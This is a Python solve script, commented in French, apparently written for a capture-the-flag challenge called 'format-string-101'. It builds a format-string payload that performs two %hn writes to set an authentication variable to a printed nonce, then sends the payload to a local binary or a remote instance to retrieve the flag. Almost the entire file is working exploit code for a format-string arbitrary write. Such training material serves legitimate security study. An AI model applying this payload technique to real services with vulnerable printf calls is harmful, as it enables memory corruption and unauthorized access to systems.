#!/usr/bin/env python3
"""format-string-101 : auth := nonce via deux ecritures %hn.
usage: solve.py HOST PORT          (remote, banniere live)
       solve.py --local ./chall    (test offline, FLAG lu par le binaire)
Layout: [ "%w1c%K$hn%w2c%(K+1)$hn" ][ pad jusqu'a 8*S ][ p64(auth) ][ p64(auth+2) ]
printf s'arrete au NUL dans p64(auth), mais les deux args %hn vivent dans les
slots de pile S et S+1 (args 6+S, 7+S), toujours lus par printf."""
import re, socket, subprocess, sys, struct

S = 8          # slot d'index de la chaine buf[0]: buf[8*S] contient &auth
ARG0 = 6       # index d'arg printf de buf[0] (verifie: %6$p -> AAAAAAAA)

def build(auth, nonce):
    lo, hi = nonce & 0xffff, nonce >> 16
    w1 = lo or 65536                       # count1 doit etre >=1
    w2 = ((hi - w1) % 65536) or 65536      # count2 cumulatif: w1 + w2 == hi (mod 65536)
    text = b"%%%dc%%%d$hn%%%dc%%%d$hn" % (w1, ARG0 + S, w2, ARG0 + S + 1)
    assert len(text) <= 8 * S, "text overruns slot area"
    body = text + b"A" * (8 * S - len(text))
    body += struct.pack("<Q", auth) + struct.pack("<Q", auth + 2)
    assert b"\n" not in body and len(body) < 255   # fgets(256)
    return body + b"\n"

def parse_banner(text):
    auth = int(re.search(r"lives at (0x[0-9a-fA-F]+)", text).group(1), 16)
    nonce = int(re.search(r"Make auth == (0x[0-9a-fA-F]+)", text).group(1), 16)
    return auth, nonce

def run_local(path):
    import os
    env = dict(os.environ, FLAG=os.environ.get("FLAG", "NCTF{REDACTED}"))
    p = subprocess.Popen([path], stdin=subprocess.PIPE, stdout=subprocess.PIPE, env=env)
    banner = b""
    while b"> " not in banner:
        c = p.stdout.read(1)
        if not c: break
        banner += c
    auth, nonce = parse_banner(banner.decode())
    out, _ = p.communicate(build(auth, nonce))
    return out.decode(errors="replace")

def run_remote(host, port):
    s = socket.create_connection((host, port))
    f = s.makefile("rb", buffering=0)
    banner = b""
    while b"> " not in banner:
        c = f.read(1)
        if not c: raise SystemExit("connection closed in banner")
        banner += c
    auth, nonce = parse_banner(banner.decode())
    print(f"[*] auth={hex(auth)} nonce={hex(nonce)}", file=sys.stderr)
    s.sendall(build(auth, nonce))
    out = b""
    while True:
        chunk = s.recv(65536)
        if not chunk: break
        out += chunk
    s.close()
    return out.decode(errors="replace")

if __name__ == "__main__":
    if sys.argv[1] == "--local":
        res = run_local(sys.argv[2])
    else:
        res = run_remote(sys.argv[1], int(sys.argv[2]))  # HOST PORT de l'instance du hub
    print(res[-400:])
